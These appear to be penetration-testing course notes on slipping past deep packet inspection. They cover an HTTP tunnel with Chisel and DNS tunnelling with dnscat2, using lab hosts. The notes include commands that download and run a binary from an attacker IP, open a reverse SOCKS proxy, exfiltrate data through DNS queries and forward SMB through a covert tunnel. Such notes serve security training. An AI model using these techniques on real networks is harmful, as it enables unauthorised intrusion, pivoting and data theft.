
### Summary
\"Deep Packet Inspection (DPI)\" is used to block or inspect specific traffic based on rules. To bypass it, we use tunneling techniques like **HTTP Tunneling with Chisel** and **DNS Tunneling with dnscat2**.

---

### 20.1 HTTP Tunneling with Chisel

#### 🧠 Key Concepts
- Only HTTP is allowed outbound, all other traffic blocked.
- No reverse shells or SSH tunneling possible.
- Use Chisel to create a reverse SOCKS proxy over HTTP.

#### 🛠️ Setup Steps
1. **Chisel Server on Kali**  
   Run:
   chisel server --port 8080 --reverse

2. **Serve Chisel via Apache**
   sudo cp \$(which chisel) /var/www/html/
   sudo systemctl start apache2

3. **Download Chisel on CONFLUENCE01:**
   wget 192.168.118.4/chisel -O /tmp/chisel && chmod +x /tmp/chisel

   If it fails with glibc error:
   - Download Chisel v1.8.1 built with Go 1.19

4. **Start Chisel Client (Reverse SOCKS):**
   /tmp/chisel client 192.168.118.4:8080 R:socks

5. **Verify SOCKS Proxy:**
   ss -ntplu

6. **SSH via SOCKS using ncat:**
   ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p' user@target

---

### 20.2 DNS Tunneling

#### 🧠 DNS Fundamentals
- DNS resolves domain names via root ➝ TLD ➝ authoritative servers.
- We can **exfiltrate data** using crafted subdomain queries.
- We can **infiltrate data** using TXT records.

#### 🧪 Exfiltration Test
1. On PGDATABASE01:
   nslookup exfiltrated-data.feline.corp

2. On FELINEAUTHORITY:
   sudo tcpdump -i ens192 udp port 53

#### 🧪 Infiltration Test
1. On FELINEAUTHORITY:
   Edit dnsmasq_txt.conf to include TXT records:
   txt-record=www.feline.corp,here's something useful!
   txt-record=www.feline.corp,here's something else less useful.

   Then:
   sudo dnsmasq -C dnsmasq_txt.conf -d

2. On PGDATABASE01:
   nslookup -type=txt www.feline.corp

---

### 20.2.2 DNS Tunneling with dnscat2

#### 🛠️ Server Setup
dnscat2-server feline.corp

#### 🛠️ Client Setup
./dnscat feline.corp

✅ Should see matching passphrase to confirm encryption

#### 📦 Port Forwarding
1. On dnscat2 server:
   listen 127.0.0.1:4455 172.16.2.11:445

2. On FELINEAUTHORITY:
   smbclient -p 4455 -L //127.0.0.1 -U hr_admin

---

### 20.3 Wrapping Up

#### 🔄 Comparison

| Feature        | Chisel (HTTP)               | dnscat2 (DNS)                  |
|----------------|-----------------------------|--------------------------------|
| Speed          | Fast                        | Slower                         |
| Protocol       | HTTP                        | DNS                            |
| Use Case       | SSH tunneling / pivoting    | Exfiltration / stealth comms   |
| Detection Risk | Medium                      | High (lots of queries)         |
| Encrypted      | Yes (via SSH in tunnel)     | Yes (built-in)                 |

---

### 🧠 Takeaways
- Adapt tools to bypass network restrictions.
- Understand binary compatibility (glibc).
- Combine tunneling with privilege escalation and pivoting techniques."
